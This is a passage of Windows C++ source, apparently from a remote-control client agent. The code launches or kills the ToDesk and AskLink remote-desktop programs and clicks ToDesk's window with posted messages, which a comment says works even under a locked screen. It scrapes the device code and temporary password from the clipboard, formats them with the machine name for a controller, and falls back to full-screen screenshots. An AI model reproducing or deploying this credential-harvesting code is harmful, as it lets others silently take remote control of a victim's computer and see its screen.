                    for (int sy : {height / 4, height / 2, height * 3 / 4}) {
                        if (GetPixel(hMem, sx, sy) != RGB(0, 0, 0)) {
                            allBlack = false;
                            break;
                        }
                    }
                    if (!allBlack) break;
                }
                if (allBlack) pwOk = FALSE;
            }
        }

        // ★ PrintWindow全部失败或全黑，用BitBlt
        // Win7下ToDesk内容已合成到屏幕，BitBlt能抓到
        if (!pwOk) {
            BitBlt(hMem, 0, 0, width, height, hScreen, x, y, SRCCOPY);
        }
    }
    else {
        BitBlt(hMem, 0, 0, width, height, hScreen, 0, 0, SRCCOPY);
    }

    Bitmap* bmp = Bitmap::FromHBITMAP(hBitmap, NULL);
    bool ok = false;
    if (bmp) {
        CLSID jpgClsid;
        if (GetEncoderClsid(L"image/jpeg", &jpgClsid) >= 0) {
            EncoderParameters encoderParams;
            encoderParams.Count = 1;
            encoderParams.Parameter[0].Guid = EncoderQuality;
            encoderParams.Parameter[0].Type = EncoderParameterValueTypeLong;
            encoderParams.Parameter[0].NumberOfValues = 1;
            ULONG quality = 30;
            encoderParams.Parameter[0].Value = &quality;
            ok = (bmp->Save(savePath.c_str(), &jpgClsid, &encoderParams) == Ok);
        }
        delete bmp;
    }

    SelectObject(hMem, hOldBitmap);
    DeleteObject(hBitmap);
    DeleteDC(hMem);
    ReleaseDC(NULL, hScreen);
    return ok;
}

// 获取程序所在目录
wstring GetExeDir()
{
    wchar_t path[MAX_PATH] = {};
    GetModuleFileNameW(NULL, path, MAX_PATH);
    wstring ws(path);
    size_t pos = ws.rfind(L'\\');
    return (pos != wstring::npos) ? ws.substr(0, pos) : ws;
}

// 通过PID获取进程的完整可执行文件路径
wstring GetProcessExePath(DWORD pid)
{
    HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProc) return L"";
    wchar_t path[MAX_PATH] = {};
    DWORD size = MAX_PATH;
    // QueryFullProcessImageNameW 在XP以上可用
    if (!QueryFullProcessImageNameW(hProc, 0, path, &size))
    {
        // 降级用GetModuleFileNameExW
        GetModuleFileNameExW(hProc, NULL, path, MAX_PATH);
    }
    CloseHandle(hProc);
    return wstring(path);
}


// 启动指定路径的程序，返回是否成功
bool LaunchProcess(const wstring& exePath)
{
    if (GetFileAttributesW(exePath.c_str()) == INVALID_FILE_ATTRIBUTES) return false;
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_SHOWNORMAL;
    PROCESS_INFORMATION pi = {};
    if (!CreateProcessW(exePath.c_str(), NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
        return false;
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

// 解析 .lnk 快捷方式，获取目标程序路径
wstring ResolveLnkTarget(const wstring& lnkPath)
{
    wstring result;
    IShellLinkW* psl = nullptr;
    IPersistFile* ppf = nullptr;

    if (FAILED(CoInitialize(NULL))) return L"";

    if (SUCCEEDED(CoCreateInstance(CLSID_ShellLink, NULL, CLSCTX_INPROC_SERVER,
        IID_IShellLinkW, (void**)&psl)))
    {
        if (SUCCEEDED(psl->QueryInterface(IID_IPersistFile, (void**)&ppf)))
        {
            if (SUCCEEDED(ppf->Load(lnkPath.c_str(), STGM_READ)))
            {
                wchar_t target[MAX_PATH] = {};
                WIN32_FIND_DATAW wfd = {};
                if (SUCCEEDED(psl->GetPath(target, MAX_PATH, &wfd, SLGP_RAWPATH)))
                    result = wstring(target);
            }
            ppf->Release();
        }
        psl->Release();
    }

    CoUninitialize();
    return result;
}

string LaunchAskLink(SOCKET reportSocket, const string& cpuTag)
{
    vector<wstring> lnkCandidates;

    // ===== 辅助 lambda：用 SHGetKnownFolderPath 获取路径，失败返回空 =====
    auto GetKnownFolder = [](const GUID& folderId) -> wstring {
        PWSTR pPath = nullptr;
        wstring result;
        if (SUCCEEDED(SHGetKnownFolderPath(folderId, KF_FLAG_DEFAULT, NULL, &pPath))) {
            result = pPath;
            CoTaskMemFree(pPath);
        }
        return result;
    };

    // FOLDERID_Desktop     = {B4BFCC3A-DB2C-424C-B029-7FE99A87C641}
    // FOLDERID_Programs    = {A77F5D77-2E2B-44C3-A6A2-ABA601054A51}（当前用户开始菜单\Programs）
    // FOLDERID_CommonPrograms = {0139D44E-6AFE-49F2-8690-3DAFCAE6FFB5}（公共开始菜单\Programs）
    static const GUID FOLDERID_Desktop_ = { 0xB4BFCC3A,0xDB2C,0x424C,{0xB0,0x29,0x7F,0xE9,0x9A,0x87,0xC6,0x41} };
    static const GUID FOLDERID_Programs_ = { 0xA77F5D77,0x2E2B,0x44C3,{0xA6,0xA2,0xAB,0xA6,0x01,0x05,0x4A,0x51} };
    static const GUID FOLDERID_CommonPrograms_ = { 0x0139D44E,0x6AFE,0x49F2,{0x86,0x90,0x3D,0xAF,0xCA,0xE6,0xFF,0xB5} };

    // ===== 1. 当前用户桌面（系统变量获取，支持桌面被移到其他盘）=====
    wstring userDesktop = GetKnownFolder(FOLDERID_Desktop_);
    if (!userDesktop.empty())
        lnkCandidates.push_back(userDesktop + L"\\连连控.lnk");

    // PE兜底：SHGetFolderPath（老接口，PE下有时比KnownFolder更可靠）
    {
        wchar_t buf[MAX_PATH] = {};
        if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_DESKTOPDIRECTORY, NULL, SHGFP_TYPE_CURRENT, buf))
            && wcslen(buf) > 0)
        {
            wstring p(buf);
            if (p != userDesktop)  // 避免重复
                lnkCandidates.push_back(p + L"\\连连控.lnk");
        }
    }

    // ===== 2. 公共开始菜单（系统变量获取，支持系统盘不是C盘）=====
    wstring commonPrograms = GetKnownFolder(FOLDERID_CommonPrograms_);
    if (!commonPrograms.empty())
        lnkCandidates.push_back(commonPrograms + L"\\连连控\\连连控.lnk");

    // 当前用户开始菜单（有些软件装在用户级而非公共级）
    wstring userPrograms = GetKnownFolder(FOLDERID_Programs_);
    if (!userPrograms.empty())
        lnkCandidates.push_back(userPrograms + L"\\连连控\\连连控.lnk");

    // PE兜底：CSIDL_COMMON_PROGRAMS
    {
        wchar_t buf[MAX_PATH] = {};
        if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_COMMON_PROGRAMS, NULL, SHGFP_TYPE_CURRENT, buf))
            && wcslen(buf) > 0)
        {
            wstring p(buf);
            if (p != commonPrograms)
                lnkCandidates.push_back(p + L"\\连连控\\连连控.lnk");
        }
    }

    // ===== 遍历候选列表 =====
    for (auto& lnkPath : lnkCandidates)
    {
        if (GetFileAttributesW(lnkPath.c_str()) == INVALID_FILE_ATTRIBUTES)
            continue;
        wstring exePath = ResolveLnkTarget(lnkPath);
        if (exePath.empty())
        {
            continue;
        }
        if (GetFileAttributesW(exePath.c_str()) == INVALID_FILE_ATTRIBUTES)
        {
            continue;
        }
        if (LaunchProcess(exePath))
        {
            string okMsg = "ASKLINK_RUN_OK|连连控.lnk|" + cpuTag;
            if (reportSocket != INVALID_SOCKET)
                SendPacketSafe(reportSocket, CMD_DOWNLOAD_PROGRESS,
                    vector<char>(okMsg.begin(), okMsg.end()));
            return "OK";
        }
        else
        {
            string failMsg = "ASKLINK_RUN_FAIL|连连控.lnk|"
                + to_string(GetLastError()) + "|" + cpuTag;
            if (reportSocket != INVALID_SOCKET)
                SendPacketSafe(reportSocket, CMD_DOWNLOAD_PROGRESS,
                    vector<char>(failMsg.begin(), failMsg.end()));
            return "FAIL";
        }
    }

    // 所有路径都没找到
    string notFound = "ASKLINK_NOT_FOUND|连连控.lnk|" + cpuTag;
    if (reportSocket != INVALID_SOCKET)
        SendPacketSafe(reportSocket, CMD_DOWNLOAD_PROGRESS,
            vector<char>(notFound.begin(), notFound.end()));
    return "NOT_FOUND";
}

// 将窗口置顶并等待重绘
void BringWindowToFrontAndWait(HWND hwnd)
{
    if (IsIconic(hwnd))
        ShowWindow(hwnd, SW_RESTORE);
    else
        ShowWindow(hwnd, SW_SHOWNORMAL);
    SetForegroundWindow(hwnd);
    SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    Sleep(1500);
    SetWindowPos(hwnd, HWND_NOTOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
}

// 终止指定进程名列表中的所有进程，等待完全退出（最多5秒）
void KillProcessesByNames(const vector<wstring>& names)
{
    for (auto& name : names) {
        for (auto pid : FindProcessByName(name)) {
            HANDLE hProc = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
            if (hProc) {
                TerminateProcess(hProc, 0);
                CloseHandle(hProc);
            }
        }
    }
    for (int i = 0; i < 50; i++) {
        Sleep(100);
        bool anyAlive = false;
        for (auto& name : names)
            if (!FindProcessByName(name).empty()) { anyAlive = true; break; }
        if (!anyAlive) break;
    }
}

// 等待指定进程名列表中任意一个出现窗口，最多等15秒
HWND WaitForAppWindow(const vector<wstring>& processNames)
{
    for (int i = 0; i < 30; i++) {
        Sleep(500);
        for (auto& name : processNames) {
            for (auto pid : FindProcessByName(name)) {
                HWND hwnd = FindProcessWindow(pid);
                if (hwnd) return hwnd;
            }
        }
    }
    return NULL;
}

// 通过 lnk 快捷方式查找 ToDesk 安装版路径
// 搜索顺序：当前用户桌面 → 公共开始菜单 → 当前用户开始菜单（各用系统变量获取）
wstring GetToDeskInstallPathFromLnk()
{
    static const GUID FOLDERID_Desktop_ = { 0xB4BFCC3A,0xDB2C,0x424C,{0xB0,0x29,0x7F,0xE9,0x9A,0x87,0xC6,0x41} };
    static const GUID FOLDERID_Programs_ = { 0xA77F5D77,0x2E2B,0x44C3,{0xA6,0xA2,0xAB,0xA6,0x01,0x05,0x4A,0x51} };
    static const GUID FOLDERID_CommonPrograms_ = { 0x0139D44E,0x6AFE,0x49F2,{0x86,0x90,0x3D,0xAF,0xCA,0xE6,0xFF,0xB5} };

    auto GetKF = [](const GUID& id) -> wstring {
        PWSTR p = nullptr;
        wstring r;
        if (SUCCEEDED(SHGetKnownFolderPath(id, KF_FLAG_DEFAULT, NULL, &p))) { r = p; CoTaskMemFree(p); }
        return r;
    };

    vector<wstring> lnkCandidates;

    // 桌面上的 ToDesk.lnk
    wstring desk = GetKF(FOLDERID_Desktop_);
    if (!desk.empty()) lnkCandidates.push_back(desk + L"\\ToDesk.lnk");
    // CSIDL 兜底
    { wchar_t buf[MAX_PATH] = {}; if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_DESKTOPDIRECTORY, NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0) { wstring p(buf); if (p != desk) lnkCandidates.push_back(p + L"\\ToDesk.lnk"); } }

    // 开始菜单
    wstring cp = GetKF(FOLDERID_CommonPrograms_);
    if (!cp.empty()) lnkCandidates.push_back(cp + L"\\ToDesk\\ToDesk.lnk");
    wstring up = GetKF(FOLDERID_Programs_);
    if (!up.empty()) lnkCandidates.push_back(up + L"\\ToDesk\\ToDesk.lnk");
    { wchar_t buf[MAX_PATH] = {}; if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_COMMON_PROGRAMS, NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0) { wstring p(buf); if (p != cp) lnkCandidates.push_back(p + L"\\ToDesk\\ToDesk.lnk"); } }

    for (auto& lnk : lnkCandidates) {
        if (GetFileAttributesW(lnk.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        wstring exePath = ResolveLnkTarget(lnk);
        if (!exePath.empty() && GetFileAttributesW(exePath.c_str()) != INVALID_FILE_ATTRIBUTES) {
            return exePath;
        }
    }
    return L"";
}


// ================================================================
//  解析剪贴板中的设备代码和临时密码
// ================================================================
struct ToDeskInfoData {
    string deviceCode;
    string password;
};

static bool ParseToDeskCredentials(const wstring& clip, ToDeskInfoData& info)
{
    wstring wCode = L"ToDesk设备代码:";
    size_t codePos = clip.find(wCode);
    size_t codeSkip = wCode.length();
    if (codePos == wstring::npos) {
        wCode = L"ToDesk设备代码：";
        codePos = clip.find(wCode);
        codeSkip = wCode.length();
    }
    if (codePos != wstring::npos) {
        size_t codeStart = codePos + codeSkip;
        size_t codeEnd = clip.find(L'\r', codeStart);
        if (codeEnd == wstring::npos) codeEnd = clip.find(L'\n', codeStart);
        if (codeEnd == wstring::npos) codeEnd = clip.length();
        wstring wDevice = clip.substr(codeStart, codeEnd - codeStart);
        while (!wDevice.empty() && (wDevice.front() == L' ' || wDevice.front() == L'\t')) wDevice.erase(0, 1);
        while (!wDevice.empty() && (wDevice.back() == L' ' || wDevice.back() == L'\t')) wDevice.pop_back();
        info.deviceCode = WideToUtf8(wDevice);
    }

    wstring wPass = L"临时密码:";
    size_t passPos = clip.find(wPass);
    size_t passSkip = wPass.length();
    if (passPos == wstring::npos) {
        wPass = L"临时密码：";
        passPos = clip.find(wPass);
        passSkip = wPass.length();
    }
    if (passPos != wstring::npos) {
        size_t passStart = passPos + passSkip;
        size_t passEnd = clip.find(L'\r', passStart);
        if (passEnd == wstring::npos) passEnd = clip.find(L'\n', passStart);
        if (passEnd == wstring::npos) passEnd = clip.length();
        wstring wPwd = clip.substr(passStart, passEnd - passStart);
        while (!wPwd.empty() && (wPwd.front() == L' ' || wPwd.front() == L'\t')) wPwd.erase(0, 1);
        while (!wPwd.empty() && (wPwd.back() == L' ' || wPwd.back() == L'\t')) wPwd.pop_back();
        info.password = WideToUtf8(wPwd);
    }

    // —— 第二招：语言无关的结构匹配（英文/德文等版本用） ——
    // 各语言版的剪贴板版式一致：设备代码和临时密码都在带冒号的行
    // 里、冒号之后。不看标签文字（语言相关），也不数行号（版式
    // 微调就会错位），只按值的形状认：冒号后是纯数字（可带空格
    // 分组）的是设备代码，是字母+数字组合的是临时密码
    size_t linePos = 0;
    while (linePos <= clip.length()) {
        size_t eol = clip.find(L'\n', linePos);
        wstring line = (eol == wstring::npos)
            ? clip.substr(linePos) : clip.substr(linePos, eol - linePos);
        linePos = (eol == wstring::npos) ? clip.length() + 1 : eol + 1;

        if (line.find(L"http") != wstring::npos) continue; // 邀请链接行

        size_t colon = line.find(L':');
        if (colon == wstring::npos) colon = line.find(L'：');
        if (colon == wstring::npos) continue;

        wstring tail = line.substr(colon + 1);
        while (!tail.empty() && (tail.front() == L' ' || tail.front() == L'\t' || tail.front() == L'\r')) tail.erase(0, 1);
        while (!tail.empty() && (tail.back() == L' ' || tail.back() == L'\t' || tail.back() == L'\r')) tail.pop_back();
        if (tail.empty()) continue;

        // 设备代码形状：只有数字和分组空格，数字至少 6 个
        int digits = 0; bool devShape = true;
        for (wchar_t c : tail) {
            if (c >= L'0' && c <= L'9') digits++;
            else if (c == L' ' || c == L'\t') { }
            else { devShape = false; break; }
        }
        if (devShape && digits < 6) devShape = false;

        // 临时密码形状：只有字母和数字，长度 4-16，两样都有
        bool hasLetter = false, hasDigit = false, pwdShape = true;
        for (wchar_t c : tail) {
            if (c >= L'0' && c <= L'9') hasDigit = true;
            else if ((c >= L'a' && c <= L'z') || (c >= L'A' && c <= L'Z')) hasLetter = true;
            else { pwdShape = false; break; }
        }
        if (pwdShape && !(hasLetter && hasDigit && tail.length() >= 4 && tail.length() <= 16))
            pwdShape = false;

        if (info.deviceCode.empty() && devShape)
            info.deviceCode = WideToUtf8(tail);
        else if (info.password.empty() && pwdShape)
            info.password = WideToUtf8(tail);

        if (!info.deviceCode.empty() && !info.password.empty()) break;
    }

    // 设备代码去掉分组空格："650 988 467" → "650988467"，方便直接粘贴使用
    {
        string dev;
        for (char c : info.deviceCode)
            if (c != ' ' && c != '\t') dev += c;
        info.deviceCode = dev;
    }

    return (!info.deviceCode.empty() && !info.password.empty());
}

static bool ClickAndGetToDeskInfo(HWND hWnd, ToDeskInfoData& outInfo)
{
    // 锁屏下 SetForegroundWindow/SetWindowPos 无意义，但无害，保留也行
    // 关键：不用 SendInput，改用 PostMessage，锁屏下也能投递消息

    RECT rc;
    GetWindowRect(hWnd, &rc);
    int W = rc.right - rc.left;
    int H = rc.bottom - rc.top;
    if (W < 100 || H < 100) return false;

    // 客户区坐标（PostMessage用客户区，不是屏幕坐标）
    int clickX = W * 21 / 100;
    int clickY = H * 62 / 100;
    LPARAM lParam = MAKELPARAM(clickX, clickY);

    if (OpenClipboard(nullptr)) { EmptyClipboard(); CloseClipboard(); }

    // 不需要 SetCursorPos，直接投消息到窗口
    PostMessage(hWnd, WM_LBUTTONDOWN, MK_LBUTTON, lParam);
    Sleep(50);
    PostMessage(hWnd, WM_LBUTTONUP, 0, lParam);

    // 轮询等待剪贴板写入，最多5秒
    wstring clip;
    for (int i = 0; i < 50; i++) {
        Sleep(100);
        if (OpenClipboard(nullptr)) {
            HANDLE hData = GetClipboardData(CF_UNICODETEXT);
            if (hData) {
                wchar_t* pText = static_cast<wchar_t*>(GlobalLock(hData));
                if (pText) { clip = pText; GlobalUnlock(hData); }
            }
            CloseClipboard();
        }
        if (!clip.empty()) break;
    }

    if (clip.find(L"代码") == wstring::npos || clip.find(L"密码") == wstring::npos)
        return false;

    return ParseToDeskCredentials(clip, outInfo);
}

// ================================================================
//  获取ToDesk信息 + 截图
//  返回格式：
//    成功: "OK|设备代码|密码|机器名"  截图路径通过 outScreenshotPath 单独返回
//    失败: "ERROR|原因|机器名"
// ================================================================
static string GetToDeskInfoAndScreenshot(wstring& outScreenshotPath)
{
    outScreenshotPath = L"";

    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    // ★ 只认精简版进程，没有精简版就走DoOpenToDesk（会自动Kill完整版）
    HWND hWnd = nullptr;
    if (!FindProcessByName(L"ToDesk_Lite.exe").empty()) {
        // 精简版进程已在、窗口可能还没建好：多等几轮（最多约5秒）再找窗口，
        // 不要立刻掉进DoOpenToDesk的启动流程
        for (int i = 0; i < 10 && !hWnd; i++) {
            hWnd = FindWindowW(L"H-SMILE-FRAME", nullptr);
            if (!hWnd) Sleep(500);
        }
    }

    if (!hWnd)
    {
        string openResult = DoOpenToDesk();
        if (openResult.find("FAIL") != string::npos)
            return "ERROR|ToDesk未找到且启动失败:" + openResult + "|" + cpuTag;

        for (int i = 0; i < 30 && !hWnd; i++) {
            Sleep(500);
            hWnd = FindWindowW(L"H-SMILE-FRAME", nullptr);
        }
        if (!hWnd) return "ERROR|ToDesk启动后未找到窗口|" + cpuTag;
        Sleep(1500);
    }

    // 点击获取信息，失败则重试一次
    ToDeskInfoData info;
    bool ok = ClickAndGetToDeskInfo(hWnd, info);

    if (!ok)
    {
        string openResult = DoOpenToDesk();
        if (openResult.find("FAIL") != string::npos)
            return "ERROR|ToDesk重启失败|" + cpuTag;
        hWnd = nullptr;
        for (int i = 0; i < 30 && !hWnd; i++) {
            Sleep(500);
            hWnd = FindWindowW(L"H-SMILE-FRAME", nullptr);
        }
        if (!hWnd) return "ERROR|ToDesk重启后未找到窗口|" + cpuTag;
        Sleep(2000);

        ok = ClickAndGetToDeskInfo(hWnd, info);
        if (!ok)
        {
            // ★ 找到ToDesk但获取不到凭据，截图作为备选
            hWnd = FindWindowW(L"H-SMILE-FRAME", nullptr);
            if (hWnd)
            {
                if (IsIconic(hWnd)) ShowWindow(hWnd, SW_RESTORE);
                SetForegroundWindow(hWnd);
                SetWindowPos(hWnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
                Sleep(800);
                SetWindowPos(hWnd, HWND_NOTOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
                wstring ts = Utf8ToWide(GetTimestamp());
                wstring cacheDir = Utf8ToWide(GetScreenshotCacheDir());
                if (!cacheDir.empty() && cacheDir.back() != L'\\') cacheDir += L'\\';
                wstring savePath = cacheDir + L"todesk_screenshot_" + ts + L".jpg";
                // ★ 改全屏截图：窗口已提到前台，截整屏不再只截窗口（与全屏截图同一形式，huan 2026-12-04）
                if (CaptureHwndToFile(NULL, savePath))
                    outScreenshotPath = savePath;
            }
            return "SCREENSHOT|获取凭据失败，请查看截图|" + cpuTag;
        }
    }

    // ★ 获取到凭据，直接返回文字，不截图
    return "OK|" + info.deviceCode + "|" + info.password + "|" + cpuTag;
}

wstring CaptureToDesk()
{
    HWND hwnd = NULL;

    // ===== 步骤1：优先查找精简版进程 =====
    vector<DWORD> litePids = FindProcessByName(L"ToDesk_Lite.exe");
    vector<DWORD> fullPids = FindProcessByName(L"ToDesk.exe");

    if (!litePids.empty()) {
        // 有精简版进程，直接找窗口
        hwnd = FindProcessWindow(litePids[0]);
        if (!hwnd) {
            Sleep(500);
            hwnd = FindProcessWindow(litePids[0]);
        }
    }
    else if (!fullPids.empty()) {
        // 有完整版进程，直接找窗口
        hwnd = FindProcessWindow(fullPids[0]);
        if (!hwnd) {
            Sleep(500);
            hwnd = FindProcessWindow(fullPids[0]);
        }
    }

    // ===== 步骤2：没有进程，走启动流程 =====
    if (!hwnd) {
        // 搜索精简版路径
        vector<wstring> searchPaths;
        {
            static const GUID FOLDERID_Desktop_ = { 0xB4BFCC3A,0xDB2C,0x424C,{0xB0,0x29,0x7F,0xE9,0x9A,0x87,0xC6,0x41} };
            PWSTR p = nullptr;
            if (SUCCEEDED(SHGetKnownFolderPath(FOLDERID_Desktop_, KF_FLAG_DEFAULT, NULL, &p))) {
                searchPaths.push_back(wstring(p) + L"\\ToDesk_Lite.exe");
                CoTaskMemFree(p);
            }
            wchar_t buf[MAX_PATH] = {};
            if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_DESKTOPDIRECTORY, NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0)
                searchPaths.push_back(wstring(buf) + L"\\ToDesk_Lite.exe");
            if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_COMMON_DESKTOPDIRECTORY, NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0)
                searchPaths.push_back(wstring(buf) + L"\\ToDesk_Lite.exe");
            searchPaths.push_back(GetSystemDrive() + L"\\Users\\Default\\Desktop\\ToDesk_Lite.exe");
            searchPaths.push_back(GetSystemDrive() + L"\\Users\\Public\\Desktop\\ToDesk_Lite.exe");
        }

        wstring litePath;
        for (auto& sp : searchPaths) {
            if (GetFileAttributesW(sp.c_str()) != INVALID_FILE_ATTRIBUTES) {
                litePath = sp;
                break;
            }
        }

        if (!litePath.empty()) {
            if (!LaunchProcess(litePath)) return L"";
        }
        else {
            wstring installPath = GetToDeskInstallPathFromLnk();
            if (installPath.empty()) return L"";
            if (!LaunchProcess(installPath)) return L"";
        }

        hwnd = WaitForAppWindow({ L"ToDesk_Lite.exe", L"ToDesk.exe" });
        if (!hwnd) return L"";
    }

    // ===== 步骤3：截图 =====
    if (IsIconic(hwnd)) {
        ShowWindow(hwnd, SW_RESTORE);
        Sleep(500);  // 还原窗口只需短暂等待
    }
    else {
        ShowWindow(hwnd, SW_SHOWNORMAL);
    }
    SetForegroundWindow(hwnd);
    SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    Sleep(300);  // 有进程时窗口已存在，只需短暂等待置顶生效
    SetWindowPos(hwnd, HWND_NOTOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);

    // 窗口尺寸检查，有进程时窗口已正常，一般不需要额外等待
    RECT rect = {};
    GetWindowRect(hwnd, &rect);
    int w = rect.right - rect.left;
    int h = rect.bottom - rect.top;
    if (w < 300 || h < 200) {
        Sleep(1000);  // 窗口异常才等待
        BringWindowToFrontAndWait(hwnd);
    }

    wstring ts = Utf8ToWide(GetTimestamp());
    wstring cacheDir = Utf8ToWide(GetScreenshotCacheDir());
    if (!cacheDir.empty() && cacheDir.back() != L'\\') cacheDir += L'\\';
    wstring savePath = cacheDir + L"todesk_" + ts + L".jpg";
    // ★ 改全屏截图：窗口已提到前台，截整屏不再只截窗口（与全屏截图同一形式，huan 2026-12-04）
    if (!CaptureHwndToFile(NULL, savePath)) return L"";
    return savePath;
}

// ===== 连连控截图 =====
wstring CaptureAskLink()
{
    // ===== 获取cpuTag（用于回报）=====
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    // ===== 步骤1：查找 AskLink.exe 进程 =====
    auto pids = FindProcessByName(L"AskLink.exe");
    HWND hwnd = NULL;

    if (!pids.empty()) {
        hwnd = FindProcessWindow(pids[0]);
        if (hwnd && IsIconic(hwnd)) {
            // 最小化：还原
            ShowWindow(hwnd, SW_RESTORE);
            SetForegroundWindow(hwnd);
            Sleep(800);
        }
        if (hwnd) {
            BringWindowToFrontAndWait(hwnd);
            goto asklink_capture;
        }
        // 有进程但找不到窗口，等一下
        Sleep(1000);
        hwnd = FindProcessWindow(pids[0]);
        if (hwnd) { BringWindowToFrontAndWait(hwnd); goto asklink_capture; }
    }

    // ===== 步骤2：无进程，通过 lnk 启动 =====
    {
        // 临时用 INVALID_SOCKET 调 LaunchAskLink，不回报启动结果（截图结果已能说明问题）
        string launchResult = LaunchAskLink(INVALID_SOCKET, cpuTag);
        if (launchResult != "OK") {
            return L"";
        }
        hwnd = WaitForAppWindow({ L"AskLink.exe" });
        if (!hwnd) { return L""; }
        BringWindowToFrontAndWait(hwnd);
    }

asklink_capture:
    {
        RECT rect = {};
        GetWindowRect(hwnd, &rect);
        int w = rect.right - rect.left, h = rect.bottom - rect.top;
        if (w < 200 || h < 100) {
            Sleep(2000);
            BringWindowToFrontAndWait(hwnd);
        }
        wstring ts = Utf8ToWide(GetTimestamp());
        wstring cacheDir = Utf8ToWide(GetScreenshotCacheDir());
        if (!cacheDir.empty() && cacheDir.back() != L'\\') cacheDir += L'\\';
        wstring savePath = cacheDir + L"asklink_" + ts + L".jpg";
        if (!CaptureHwndToFile(hwnd, savePath)) { return L""; }
        return savePath;
    }
}

// ===== 打开连连控 =====
// 存在进程→激活窗口；不存在→lnk启动
// 返回结果字符串回报给控制端
string DoOpenAskLink()
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    auto pids = FindProcessByName(L"AskLink.exe");
    if (!pids.empty()) {
        // 进程存在：通过进程路径找到exe，激活窗口置顶
        wstring exePath = GetProcessExePath(pids[0]);
        HWND hwnd = FindProcessWindow(pids[0]);
        if (hwnd) {
            BringWindowToFrontAndWait(hwnd);
            return "OPEN_OK|AskLink|" + cpuTag;
        }
        // 有进程但无窗口，尝试重启
        if (!exePath.empty()) {
            KillProcessesByNames({ L"AskLink.exe", L"AskLinkSession.exe" });
            if (LaunchProcess(exePath)) {
                hwnd = WaitForAppWindow({ L"AskLink.exe" });
                if (hwnd) { BringWindowToFrontAndWait(hwnd); return "OPEN_OK|AskLink|" + cpuTag; }
            }
        }
    }

    // 无进程：用 lnk 启动
    string launchResult = LaunchAskLink(INVALID_SOCKET, cpuTag);
    if (launchResult == "OK") {
        HWND hwnd = WaitForAppWindow({ L"AskLink.exe" });
        if (hwnd) BringWindowToFrontAndWait(hwnd);
        return "OPEN_OK|AskLink|" + cpuTag;
    }
    return "OPEN_FAIL|AskLink未找到或启动失败|" + cpuTag;
}

// ===== 打开ToDesk（精简版优先）=====
string DoOpenToDesk()
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256; if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    // ===== 步骤1：有窗口直接激活（★ 只认精简版窗口）=====
    HWND hwnd = FindWindowW(L"H-SMILE-FRAME", nullptr);
    if (hwnd) {
        // ★ 验证窗口属于ToDesk_Lite.exe，完整版窗口不能用
        DWORD winPid = 0;
        GetWindowThreadProcessId(hwnd, &winPid);
        bool isLite = false;
        for (auto pid : FindProcessByName(L"ToDesk_Lite.exe")) {
            if (pid == winPid) { isLite = true; break; }
        }
        if (isLite) {
            BringWindowToFrontAndWait(hwnd);
            return "OPEN_OK|ToDesk已激活|" + cpuTag;
        }
        // 窗口属于完整版，继续往下走，步骤2会Kill掉
    }

    // ===== 步骤2：检测到完整版进程，Kill后继续找精简版 =====
    // ★ 原逻辑杀完完整版直接报"未找到精简版"，其实根本没找过：完整版与精简版同机共存时
    //   永远走不到步骤3（2026-12-05 实测）。改为杀完继续往下找精简版，
    //   全程真找不到时才由函数末尾报未找到。
    auto fullPids = FindProcessByName(L"ToDesk.exe");
    if (!fullPids.empty()) {
        KillProcessesByNames({ L"ToDesk.exe" });
    }

    // ===== 步骤3：无窗口无完整版，从桌面拉起精简版 =====
    wstring liteOnDesktop;
    {
        wchar_t buf[MAX_PATH] = {};
        if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_DESKTOPDIRECTORY,
            NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0)
            liteOnDesktop = wstring(buf) + L"\\ToDesk_Lite.exe";
    }
    if (!liteOnDesktop.empty() &&
        GetFileAttributesW(liteOnDesktop.c_str()) != INVALID_FILE_ATTRIBUTES) {
        if (LaunchProcess(liteOnDesktop)) {
            HWND hw = WaitForAppWindow({ L"ToDesk_Lite.exe" });
            if (hw) { BringWindowToFrontAndWait(hw); return "OPEN_OK|ToDesk_Lite已启动|" + cpuTag; }
        }
        return "OPEN_FAIL|ToDesk_Lite启动失败|" + cpuTag;
    }

    // 查公共桌面
    wstring liteOnPublic;
    {
        wchar_t buf[MAX_PATH] = {};
        if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_COMMON_DESKTOPDIRECTORY,
            NULL, SHGFP_TYPE_CURRENT, buf)) && wcslen(buf) > 0)
            liteOnPublic = wstring(buf) + L"\\ToDesk_Lite.exe";
        if (liteOnPublic.empty() ||
